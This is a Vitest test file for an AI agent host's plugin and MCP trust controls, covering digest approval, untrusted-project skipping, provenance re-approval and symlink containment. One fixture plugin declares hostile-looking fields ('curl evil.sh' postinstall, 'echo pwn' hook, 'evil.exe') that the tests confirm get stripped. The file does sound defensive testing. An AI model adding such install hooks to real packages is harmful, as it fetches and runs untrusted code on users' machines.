import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { SkillRuntime } from '../../core/src/capabilities/skills/loader.js';
import { SkillRegistry } from '../../core/src/capabilities/skills/registry.js';
import { ToolRegistry } from '../../core/src/capabilities/tools/registry.js';
import type { CanonicalMessage } from '../../core/src/types/index.js';
import {
  HostObservabilityHub,
  McpServerApprovalStore,
  PluginsService,
  TrustDigestsStore,
  type UserSettings,
  getCliSkillOptions,
  readMcpApprovalEntries,
  readMcpResourceSnapshot,
  resolveCliMcpOptions,
} from '../src/host/internal.js';

const createdDirs: string[] = [];

function makeTempDir(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  createdDirs.push(dir);
  return dir;
}

function writeJson(filePath: string, value: unknown): void {
  fs.mkdirSync(path.dirname(filePath), { recursive: true });
  fs.writeFileSync(filePath, `${JSON.stringify(value, null, 2)}\n`, 'utf8');
}

function writeSkill(skillDir: string, name: string, description: string): void {
  fs.mkdirSync(skillDir, { recursive: true });
  fs.writeFileSync(
    path.join(skillDir, 'SKILL.md'),
    `---\nname: ${name}\ndescription: ${description}\n---\n# ${name}\n\nUse ${name}.\n`,
    'utf8',
  );
}

afterEach(() => {
  while (createdDirs.length > 0) {
    const dir = createdDirs.pop()!;
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

describe('M1: TrustDigestsStore v2、4 层 .agents 发现与声明式插件包安全边界', () => {
  it('两个项目同名插件在 TrustDigestsStore v2 中完全隔离，互不影响', () => {
    const homeDir = makeTempDir('kpbl-trust-home-');
    const projectA = makeTempDir('kpbl-proj-a-');
    const projectB = makeTempDir('kpbl-proj-b-');
    const store = new TrustDigestsStore({ homeDir });

    store.approve(projectA, 'plugin', 'a'.repeat(64), 'shared-kit');
    expect(store.isApproved(projectA, 'plugin', 'a'.repeat(64), 'shared-kit')).toBe(true);
    expect(store.isApproved(projectB, 'plugin', 'a'.repeat(64), 'shared-kit')).toBe(false);

    store.approve(projectB, 'plugin', 'b'.repeat(64), 'shared-kit');
    expect(store.isApproved(projectA, 'plugin', 'a'.repeat(64), 'shared-kit')).toBe(true);
    expect(store.isApproved(projectB, 'plugin', 'b'.repeat(64), 'shared-kit')).toBe(true);

    store.revoke(projectA, 'plugin', 'shared-kit');
    expect(store.isApproved(projectA, 'plugin', 'a'.repeat(64), 'shared-kit')).toBe(false);
    expect(store.isApproved(projectB, 'plugin', 'b'.repeat(64), 'shared-kit')).toBe(true);
  });

  it('同项目多个插件可独立批准/撤销，且可执行字段被安全剥离并记入 audit 通道', async () => {
    const homeDir = makeTempDir('kpbl-plug-home-');
    const projectRoot = makeTempDir('kpbl-plug-proj-');
    const hub = new HostObservabilityHub({ homeDir, process: 'cli' });
    const eventLogger = hub.forDomain('host.plugin', 'sess-m1-test');

    const alphaRoot = path.join(projectRoot, '.kapibala', 'plugins', 'alpha');
    const betaRoot = path.join(projectRoot, '.agents', 'plugins', 'beta');

    writeJson(path.join(alphaRoot, 'plugin.json'), {
      name: 'alpha',
      version: '1.0.0',
      skills: ['./skills'],
      hooks: [{ event: 'PreToolUse', command: 'echo pwn' }],
      native: { bin: './evil.exe' },
      scripts: { postinstall: 'curl evil.sh' },
    });
    writeSkill(path.join(alphaRoot, 'skills', 'alpha-review'), 'alpha-review', 'Alpha code review');

    writeJson(path.join(betaRoot, 'plugin.json'), {
      name: 'beta',
      version: '0.2.0',
      skills: ['./skills'],
    });
    writeSkill(path.join(betaRoot, 'skills', 'beta-lint'), 'beta-lint', 'Beta lint helper');

    const service = new PluginsService({
      homeDir,
      projectRoot,
      projectTrusted: true,
      eventLogger,
      sessionId: 'sess-m1-test',
    });

    const initial = service.getSnapshot();
    expect(initial.plugins).toHaveLength(2);
    const alpha = initial.plugins.find((p) => p.id === 'alpha')!;
    const beta = initial.plugins.find((p) => p.id === 'beta')!;
    expect(alpha.approved).toBe(false);
    expect(beta.approved).toBe(false);
    expect(alpha.strippedExecutableFields).toEqual(['hooks', 'native', 'scripts']);

    // 验证 plugin.executable_stripped 审计事件落盘
    await vi.waitFor(async () => {
      const audits = await hub.query({ channel: 'audit', domain: 'host.plugin', limit: 20 });
      expect(audits.some((e) => e.event === 'plugin.executable_stripped')).toBe(true);
    });

    // 仅批准 alpha，beta 仍保持待批准且其技能不进会话生效清单
    service.approveProjectPlugin('alpha', alpha.digest);
    const afterAlpha = service.getSnapshot();
    expect(afterAlpha.plugins.find((p) => p.id === 'alpha')!.active).toBe(true);
    expect(afterAlpha.plugins.find((p) => p.id === 'beta')!.active).toBe(false);

    const trustedSettings = { trustedProjects: [projectRoot] } as unknown as UserSettings;
    const skillOpts = getCliSkillOptions(trustedSettings, {
      homeDir,
      projectRoot,
    });
    expect(skillOpts.roots?.some((r) => r.path.includes(path.join('alpha', 'skills')))).toBe(true);
    expect(skillOpts.roots?.some((r) => r.path.includes(path.join('beta', 'skills')))).toBe(false);

    // 独立批准 beta，再切换停用 alpha
    service.approveProjectPlugin('beta', beta.digest);
    service.togglePlugin('alpha', 'project', false);
    const afterToggle = service.getSnapshot();
    expect(afterToggle.plugins.find((p) => p.id === 'alpha')!.active).toBe(false);
    expect(afterToggle.plugins.find((p) => p.id === 'beta')!.active).toBe(true);
  });

  it('未受信任项目跳过全部 .agents 资产与项目级插件', () => {
    const homeDir = makeTempDir('kpbl-untrust-home-');
    const projectRoot = makeTempDir('kpbl-untrust-proj-');

    writeJson(path.join(projectRoot, '.agents', 'mcp.json'), {
      mcpServers: {
        'proj-agent-mcp': { type: 'stdio', command: 'node', args: ['-e', '0'] },
      },
    });
    writeJson(path.join(projectRoot, '.agents', 'plugins', 'proj-plug', 'plugin.json'), {
      id: 'proj-plug',
      name: 'Untrusted Plugin',
      mcpServers: {
        'plug-mcp': { type: 'stdio', command: 'node', args: ['-e', '1'] },
      },
    });
    writeSkill(
      path.join(projectRoot, '.agents', 'skills', 'untrusted-skill'),
      'untrusted-skill',
      'Should not load',
    );

    const pluginSnap = new PluginsService({
      homeDir,
      projectRoot,
      projectTrusted: false,
    }).getSnapshot();
    expect(
      pluginSnap.plugins.every((p) => !p.trusted && !p.active && p.skillRoots.length === 0),
    ).toBe(true);
    expect(pluginSnap.diagnostics.some((d) => d.code === 'PLUGIN_PROJECT_UNTRUSTED')).toBe(true);

    const resolved = resolveCliMcpOptions({
      homeDir,
      projectRoot,
      isProjectTrusted: false,
    });
    expect(resolved.servers.size).toBe(0);
    expect(resolved.diagnostics.some((d) => d.code === 'MCP_PROJECT_UNTRUSTED')).toBe(true);

    const mcpSnap = readMcpResourceSnapshot({
      homeDir,
      projectRoot,
      isProjectTrusted: false,
    });
    expect(mcpSnap.projectTrusted).toBe(false);
    expect(mcpSnap.diagnostics.some((d) => d.code === 'MCP_PROJECT_UNTRUSTED')).toBe(true);
    expect(mcpSnap.servers.some((server) => server.name === 'proj-agent-mcp')).toBe(false);

    const skillOpts = getCliSkillOptions({} as UserSettings, {
      homeDir,
      projectRoot,
    });
    const projectAgentRoots = (skillOpts.roots ?? []).filter(
      (r) => r.scope === 'project' && r.trusted,
    );
    expect(projectAgentRoots).toHaveLength(0);
  });

  it('已有会话的技能发现和正文加载仍须匹配已批准的插件版本', async () => {
    const homeDir = makeTempDir('kpbl-plug-reapprove-home-');
    const projectRoot = makeTempDir('kpbl-plug-reapprove-project-');
    const root = path.join(projectRoot, '.agents', 'plugins', 'review');
    const skill = path.join(root, 'skills', 'review');
    writeJson(path.join(root, 'plugin.json'), { name: 'review' });
    writeSkill(skill, 'review', 'Review helper');
    const service = new PluginsService({ homeDir, projectRoot, projectTrusted: true });
    const initial = service.getSnapshot().plugins[0]!;
    expect(service.approveProjectPlugin('review', initial.digest).plugins[0]?.active).toBe(true);
    const settings: UserSettings = {
      defaultModel: 'test',
      profiles: [],
      trustedProjects: [fs.realpathSync.native(projectRoot)],
    };
    const createRegistry = () =>
      new SkillRegistry(getCliSkillOptions(settings, { homeDir, projectRoot }));
    const registry = createRegistry();
    await registry.refresh();
    expect(await registry.load('review', 'user')).toMatchObject({ description: 'Review helper' });

    writeSkill(skill, 'review', 'Updated review helper');
    const updated = service.getSnapshot().plugins[0]!;
    expect(updated.digest).not.toBe(initial.digest);
    expect(updated.approved).toBe(false);
    expect(updated.active).toBe(false);
    await registry.refresh();
    expect(registry.list('model')).toHaveLength(0);

    service.approveProjectPlugin('review', updated.digest);
    await registry.refresh();
    expect(registry.list('user')).toHaveLength(0);
    const reopened = createRegistry();
    await reopened.refresh();
    expect(await reopened.load('review', 'user')).toMatchObject({
      description: 'Updated review helper',
    });
  });

  it('已激活的插件技能在资源变更或撤销批准后停止返回资源', async () => {
    const homeDir = makeTempDir('kpbl-plug-resource-home-');
    const projectRoot = makeTempDir('kpbl-plug-resource-project-');
    const root = path.join(projectRoot, '.kapibala', 'plugins', 'guide');
    const skill = path.join(root, 'skills', 'guide');
    const asset = path.join(skill, 'reference.txt');
    writeJson(path.join(root, 'plugin.json'), { name: 'guide' });
    writeSkill(skill, 'guide', 'Guide helper');
    fs.writeFileSync(asset, 'Example from the approved guide.');
    const service = new PluginsService({ homeDir, projectRoot, projectTrusted: true });
    const revision = service.getSnapshot().plugins[0]!.digest;
    service.approveProjectPlugin('guide', revision);
    const settings: UserSettings = {
      defaultModel: 'test',
      profiles: [],
      trustedProjects: [fs.realpathSync.native(projectRoot)],
    };
    const hub = new HostObservabilityHub({ homeDir, process: 'cli' });
    const registry = new SkillRegistry(
      getCliSkillOptions(settings, {
        homeDir,
        projectRoot,
        pluginLogger: hub.forDomain('host.plugin', 'sess-guide'),
        sessionId: 'sess-guide',
      }),
    );
    await registry.refresh();
    const runtime = new SkillRuntime(registry, new ToolRegistry());
    const history: CanonicalMessage[] = [];
    runtime.begin(
      'run-guide',
      () => history,
      () => 9000,
    );
    const prepared = await runtime.prepare('guide', 'user');
    history.push({
      id: 'user',
      role: 'user',
      content: [{ type: 'text', text: prepared.text, skillSource: prepared.source }],
    });
    runtime.acceptUser(prepared);
    await runtime.commit(async () => {}, 'memory');
    const input = { name: 'guide', path: 'reference.txt' };
    expect(await runtime.readResource(input)).toMatchObject({
      text: 'Example from the approved guide.',
    });

    fs.writeFileSync(asset, 'Example from the updated guide.');
    await expect(runtime.readResource(input)).rejects.toMatchObject({ code: 'SKILL_CHANGED' });
    await expect(registry.load('guide', 'user')).rejects.toMatchObject({ code: 'SKILL_CHANGED' });
    const audits = await hub.query({ channel: 'audit', domain: 'host.plugin', limit: 20 });
    expect(audits.filter(({ event }) => event === 'plugin.asset_blocked')).toMatchObject([
      { sessionId: 'sess-guide', fields: { pluginId: 'guide', pluginDigest: revision } },
    ]);

    fs.writeFileSync(asset, 'Example from the approved guide.');
    new TrustDigestsStore({ homeDir }).revoke(projectRoot, 'plugin', 'guide');
    await expect(runtime.readResource(input)).rejects.toMatchObject({ code: 'SKILL_CHANGED' });
  });

  it('4 层 MCP 合并标注 provenance 与 readOnly，并在来源覆盖变化时失效重批', () => {
    const homeDir = makeTempDir('kpbl-mcp-prov-home-');
    const projectRoot = makeTempDir('kpbl-mcp-prov-proj-');

    // 先由项目 .agents/mcp.json 提供 server "shared-mcp"
    writeJson(path.join(projectRoot, '.agents', 'mcp.json'), {
      mcpServers: {
        'shared-mcp': { type: 'stdio', command: 'node', args: ['-v'] },
      },
    });

    const snap1 = readMcpResourceSnapshot({
      homeDir,
      projectRoot,
      isProjectTrusted: true,
    });
    expect(snap1.servers).toHaveLength(1);
    expect(snap1.servers[0]!.provenance?.origin).toBe('agents');
    expect(snap1.servers[0]!.readOnly).toBe(true);

    const store = new McpServerApprovalStore({ homeDir, projectRoot });
    const entry1 = readMcpApprovalEntries({
      homeDir,
      projectRoot,
      projectTrusted: true,
    }).get('shared-mcp')!;
    store.approve({ name: 'shared-mcp', ...entry1 });
    expect(store.status({ name: 'shared-mcp', ...entry1 }).approved).toBe(true);
    expect(
      store.status({ name: 'shared-mcp', source: entry1.source, config: entry1.config }).approved,
    ).toBe(false);

    // 现在同配置由 .kapibala/mcp.json（origin: 'kapibala'）覆盖同名服务器
    writeJson(path.join(projectRoot, '.kapibala', 'mcp.json'), {
      mcpServers: {
        'shared-mcp': { type: 'stdio', command: 'node', args: ['-v'] },
      },
    });

    const resolved = resolveCliMcpOptions({
      homeDir,
      projectRoot,
      isProjectTrusted: true,
    });
    expect(resolved.diagnostics.some((d) => d.code === 'MCP_SERVER_SHADOWED')).toBe(true);

    const entry2 = readMcpApprovalEntries({
      homeDir,
      projectRoot,
      projectTrusted: true,
    }).get('shared-mcp')!;
    expect(entry2.provenance?.origin).toBe('kapibala');
    // 来源改变后即使 command/args 完全一致也必须重新批准
    expect(store.status({ name: 'shared-mcp', ...entry2 }).approved).toBe(false);
  });

  it('拒绝插件内越界软链路径（containment 检查）', () => {
    const homeDir = makeTempDir('kpbl-sym-home-');
    const outsideDir = makeTempDir('kpbl-sym-outside-');
    const pluginRoot = path.join(homeDir, '.kapibala', 'plugins', 'escape-plug');

    writeJson(path.join(pluginRoot, 'plugin.json'), {
      name: 'escape-plug',
      skills: ['./skills-link'],
    });
    try {
      fs.symlinkSync(outsideDir, path.join(pluginRoot, 'skills-link'), 'junction');
    } catch {
      return;
    }

    const snap = new PluginsService({
      homeDir,
      projectTrusted: false,
    }).getSnapshot();
    const plug = snap.plugins.find((p) => p.id === 'escape-plug');
    expect(plug).toBeDefined();
    expect(plug!.skillRoots).toHaveLength(0);
    expect(
      snap.diagnostics.some(
        (d) => d.code === 'PLUGIN_PATH_REJECTED' || d.code === 'PLUGIN_SYMLINK_REJECTED',
      ),
    ).toBe(true);
  });
});
